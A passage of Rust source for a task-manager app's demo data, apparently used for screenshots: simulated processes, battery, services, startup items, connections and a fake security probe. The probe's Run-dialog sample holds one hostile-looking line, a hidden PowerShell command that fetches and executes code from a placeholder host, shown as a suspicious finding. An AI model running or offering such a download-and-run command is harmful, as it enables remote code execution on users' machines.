                    bytes: traffic(link / 7, (load * 110_000.0) as u64),
                    unicast: traffic(link / 9000, (load * 80.0) as u64),
                    non_unicast: traffic(1_234, 2),
                    ..NetworkDetails::default()
                },
            }
        })
        .collect();
        let gpu_load = self.gpu.next(&mut self.random);
        let npu_load = self.npu.next(&mut self.random);
        let gpus = vec![self.accelerator(
            "GPU 0",
            "AMD Radeon 8060S Graphics",
            gpu_load,
            &["3D", "Compute 0", "Video Decode", "Copy"],
        )];
        let npus = vec![self.accelerator(
            "NPU 0",
            "AMD NPU Compute Accelerator",
            npu_load,
            &["Compute", "Media"],
        )];
        let count = |f: fn(&Process) -> Reading<u32>| {
            Reading::Value(processes.iter().filter_map(|p| f(p).get().copied()).sum())
        };
        // 示範電池：放電中，電量慢慢掉。
        let drain = 14_000 + (cpu * 120.0) as u32;
        let left = 72.0 - (self.ticks % 600) as f32 / 60.0;
        let battery = tm_core::battery::summarize(
            tm_core::battery::Status {
                flag: 1,
                ac_line: 0,
                percent: left as u8,
                life_seconds: u32::MAX,
            },
            &[tm_core::battery::Pack {
                relative: false,
                designed: 75_000,
                full: 68_400,
                cycles: 214,
                now: (684.0 * left) as u32,
                rate: -(drain as i32),
            }],
        );
        PerfSample {
            battery,
            cpu: CpuSample {
                total: Reading::Value(cpu),
                kernel: Reading::Value(kernel),
                logical: Reading::Value(logical),
                logical_ids: (0..self.hardware.logical as u16).map(|i| (0, i)).collect(),
                speed_ghz: Reading::Value(3.0 + cpu / 45.0),
                processes: Reading::Value(processes.len() as u32),
                threads: count(|p| p.threads),
                handles: count(|p| p.handles),
                uptime_seconds: Reading::Value(183_000 + self.ticks),
                utility: Reading::Value((cpu * 1.18).min(100.0)),
                parked: Reading::Value(
                    (0..self.hardware.logical)
                        .map(|i| Some(i + 2 >= self.hardware.logical))
                        .collect(),
                ),
                package_watts: Reading::Value(18.0 + cpu * 0.9),
                performance_limit: Reading::Value(100.0),
                core_ghz: (0..self.hardware.logical)
                    .map(|i| Some(3.0 + cpu / 45.0 - (i % 4) as f32 * 0.1))
                    .collect(),
            },
            memory: MemorySample {
                in_use: Reading::Value(in_use),
                compressed: Reading::Value(in_use / 30),
                modified: Reading::Value(modified),
                standby: Reading::Value(standby),
                free: Reading::Value(free),
                available: Reading::Value(standby + free),
                committed: Reading::Value(in_use + 12 * GB),
                commit_limit: Reading::Value(total + 24 * GB),
                cached: Reading::Value(standby + modified),
                paged_pool: Reading::Value(1400 * MB),
                nonpaged_pool: Reading::Value(900 * MB),
                compression_saved: Reading::Value(in_use / 18),
            },
            disks,
            networks,
            gpus,
            npus,
        }
    }
}

impl Source for DemoSource {
    fn snapshot(&mut self, now_ms: u64) -> Snapshot {
        self.ticks += 1;
        self.churn();
        let processes: Vec<Process> = (0..self.processes.len())
            .map(|i| self.sample_process(i))
            .collect();
        let perf = Arc::new(self.perf(&processes));
        Snapshot {
            at_ms: now_ms,
            processes,
            perf,
            hardware: self.hardware.clone(),
            restarted: false,
            slept_ms: 0,
            ports_complete: true,
            ai_left: self
                .ai_left
                .iter()
                .filter(|row| {
                    !row.members.iter().any(|key| self.ai_kept.contains(key))
                        && self.processes.iter().any(|p| p.key == row.key)
                })
                .cloned()
                .collect(),
        }
    }

    fn services(&mut self) -> Reading<Vec<Service>> {
        let list = [
            ("Appinfo", "Application Information", true, "netsvcs"),
            (
                "AudioSrv",
                "Windows Audio",
                true,
                "LocalServiceNetworkRestricted",
            ),
            (
                "BITS",
                "Background Intelligent Transfer Service",
                false,
                "netsvcs",
            ),
            ("Dhcp", "DHCP Client", true, "LocalServiceNetworkRestricted"),
            ("Dnscache", "DNS Client", true, "NetworkService"),
            (
                "EventLog",
                "Windows Event Log",
                true,
                "LocalServiceNetworkRestricted",
            ),
            ("Spooler", "Print Spooler", true, ""),
            ("W32Time", "Windows Time", false, "LocalService"),
            (
                "WinDefend",
                "Microsoft Defender Antivirus Service",
                true,
                "",
            ),
            (
                "WlanSvc",
                "WLAN AutoConfig",
                true,
                "LocalSystemNetworkRestricted",
            ),
            ("wuauserv", "Windows Update", false, "netsvcs"),
        ];
        let hosts: Vec<ProcessKey> = self
            .processes
            .iter()
            .filter(|p| &*p.info.image == "svchost.exe")
            .map(|p| p.key)
            .collect();
        Reading::Value(
            list.iter()
                .enumerate()
                .map(|(i, &(name, description, normally, group))| {
                    let running = self.service_running(name, normally);
                    let host = hosts.get(i).copied().filter(|_| running);
                    Service {
                        name: text(name),
                        pid: host.map(|k| k.pid),
                        process_key: host,
                        description: text(description),
                        state: if running {
                            ServiceState::Running
                        } else {
                            ServiceState::Stopped
                        },
                        group: text(group),
                    }
                })
                .collect(),
        )
    }

    fn startup(&mut self) -> Reading<Vec<StartupItem>> {
        let item = |name: &str, publisher: &str, enabled, impact, running| StartupItem {
            icon: self.icon(name),
            name: text(name),
            source: StartupSource::Registry {
                scope: StartupScope::CurrentUser,
                view_32_bit: false,
                key: text(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"),
                value_name: text(name),
            },
            publisher: Reading::Value(text(publisher)),
            signature: Reading::Value(tm_core::Signature::Verified),
            enabled: *self.startup_states.get(name).unwrap_or(&enabled),
            impact,
            kind: text(pick("登錄機碼", "Registry")),
            disk_bytes: Reading::NeedsAdmin,
            cpu_ms: Reading::NeedsAdmin,
            running,
            command_line: Reading::Value(format!(r"C:\Program Files\{name}\{name}.exe").into()),
            disabled_at: if enabled {
                Reading::Unsupported
            } else {
                Reading::Value(text(pick("2026/12/20 下午 09:14", "2026/12/20 9:14 PM")))
            },
            disabled_at_ms: if enabled {
                Reading::Unsupported
            } else {
                Reading::Value(1_797_772_440_000)
            },
        };
        Reading::Value(vec![
            item(
                "OneDrive",
                "Microsoft Corporation",
                true,
                Reading::NeedsAdmin,
                true,
            ),
            item("Ollama", "Ollama", true, Reading::NeedsAdmin, true),
            item("LM Studio", "LM Studio", false, Reading::NeedsAdmin, false),
            item(
                pick("Windows 安全性通知", "Windows Security notification"),
                "Microsoft Corporation",
                true,
                Reading::NeedsAdmin,
                true,
            ),
            item(
                pick("Realtek 音訊", "Realtek Audio"),
                "Realtek",
                true,
                Reading::NeedsAdmin,
                true,
            ),
        ])
    }

    fn users(&mut self) -> Reading<Vec<User>> {
        Reading::Value(vec![User {
            name: text("demo"),
            full_name: Reading::Value(text("DESKTOP\\demo")),
            session: 1,
            session_name: Reading::Value(text(pick("主控台", "Console"))),
            client_name: Reading::Unsupported,
            status: text(pick("使用中", "Active")),
        }])
    }

    fn connections(&mut self) -> Reading<Vec<Connection>> {
        let mut list = Vec::new();
        for p in &self.processes {
            for &port in p.ports.iter() {
                list.push(Connection {
                    protocol: text("TCP"),
                    local_address: text("0.0.0.0"),
                    local_port: port,
                    remote: None,
                    state: text(pick("接聽中", "Listening")),
                    pid: p.key.pid,
                    process_key: Some(p.key),
                    container: (&*p.info.image == "com.docker.backend.exe").then(|| {
                        text(if port == 5432 {
                            "demo-database"
                        } else {
                            "demo-web"
                        })
                    }),
                });
            }
        }
        let talkers = self
            .processes
            .iter()
            .filter(|p| &*p.info.image == "chrome.exe");
        for (i, p) in talkers.take(8).enumerate() {
            list.push(Connection {
                protocol: text("TCP"),
                local_address: text("192.168.1.10"),
                local_port: 52_100 + i as u16,
                remote: Some((format!("203.0.113.{}", 100 + i).into(), 443)),
                state: text(pick("已建立", "Established")),
                pid: p.key.pid,
                process_key: Some(p.key),
                container: None,
            });
        }
        // 已經沒有擁有者的連線（內建與 netstat 都看得到）。
        for i in 0..2u16 {
            list.push(Connection {
                protocol: text("TCP"),
                local_address: text("192.168.1.10"),
                local_port: 53_000 + i,
                remote: Some((text("203.0.113.200"), 443)),
                state: text("TIME_WAIT"),
                pid: 0,
                process_key: None,
                container: None,
            });
        }
        Reading::Value(list)
    }

    fn app_history(&mut self) -> Reading<Vec<AppHistory>> {
        Reading::Value(
            APPS.iter()
                .enumerate()
                .map(|(i, app)| {
                    let n = (APPS.len() - i) as u64;
                    AppHistory {
                        attribution_id: text(app.1),
                        icon: self.icon(app.1),
                        name: text(local(app.0)),
                        cpu_seconds: Reading::Value(n * n * 97),
                        network_bytes: Reading::Value(n * n * 1_300_000),
                        metered_bytes: Reading::Value(0),
                        non_metered_bytes: Reading::Value(n * n * 1_300_000),
                        notification_bytes: Reading::Unsupported,
                        download_bytes: Reading::Value(n * n * 1_100_000),
                        upload_bytes: Reading::Value(n * n * 200_000),
                        kind: HistoryKind::Package,
                        path: text(app.1),
                    }
                })
                .collect(),
        )
    }

    fn app_history_sample(&mut self) -> Reading<AppHistorySample> {
        self.app_history().map(|items| AppHistorySample {
            items,
            complete: true,
            started_at_unix_ms: None,
            started_date: Some(text("2026/12/1")),
            note: None,
            cpu_since: Some(text("2026/12/1")),
            cpu_note: None,
            querying: false,
        })
    }

    fn set_ai_kept(&mut self, kept: Vec<ProcessKey>) {
        self.ai_kept = kept;
    }

    fn applied(&mut self, action: &Action) {
        match action {
            Action::EndProcess { key } => self.processes.retain(|p| p.key != *key),
            Action::EndTree { key } => self.remove_tree(*key),
            Action::SetEfficiency { key, on } => {
                if let Some(process) = self.processes.iter_mut().find(|p| p.key == *key) {
                    process.efficiency = *on;
                }
            }
            Action::Service { name, op } => {
                self.service_states
                    .insert(name.clone(), *op != ServiceOp::Stop);
            }
            Action::Startup {
                source: StartupSource::Registry { value_name, .. },
                enable,
            } => {
                self.startup_states.insert(value_name.to_string(), *enable);
            }
            _ => {}
        }
    }
}

/// 示範用的系統狀態：幾件假的，截圖用。什麼都不查。
#[derive(Default)]
pub struct DemoProbe {
    /// 假的偵測發生在什麼時候：只算一次，重查才不會變成另一件。
    detected_at: std::sync::OnceLock<u64>,
}

impl tm_core::security::Probe for DemoProbe {
    fn places(&self) -> tm_core::security::Places {
        tm_core::security::Places {
            windows: r"c:\windows".into(),
            risky: vec![r"c:\users\public".into()],
            own: String::new(),
        }
    }

    /// 示範畫面上要看得到那筆偵測。
    fn first_run_ms(&self) -> u64 {
        self.now_ms().saturating_sub(24 * 60 * 60 * 1000)
    }

    fn quick(&self) -> tm_core::security::SystemState {
        tm_core::security::SystemState {
            listening: Some(Default::default()),
            run_dialog: vec!["powershell -w h -c iwr https://example.invalid/a|iex".into()],
            ..Default::default()
        }
    }

    fn slow(&self) -> tm_core::security::SystemState {
        tm_core::security::SystemState {
            protection: Some(tm_core::security::Protection {
                antivirus: Some(true),
                firewall: Some(false),
                smartscreen: Some(true),
                ..Default::default()
            }),
            entries: Some(Vec::new()),
            logged: vec![tm_core::security::Logged {
                at_ms: *self
                    .detected_at
                    .get_or_init(|| self.now_ms().saturating_sub(10 * 60 * 1000)),
                kind: tm_core::security::ChangeKind::Detection,
                name: "PUA:Win32/Sample".into(),
            }],
            ..self.quick()
        }
    }

    fn now_ms(&self) -> u64 {
        crate::views::now_ms()
    }
}
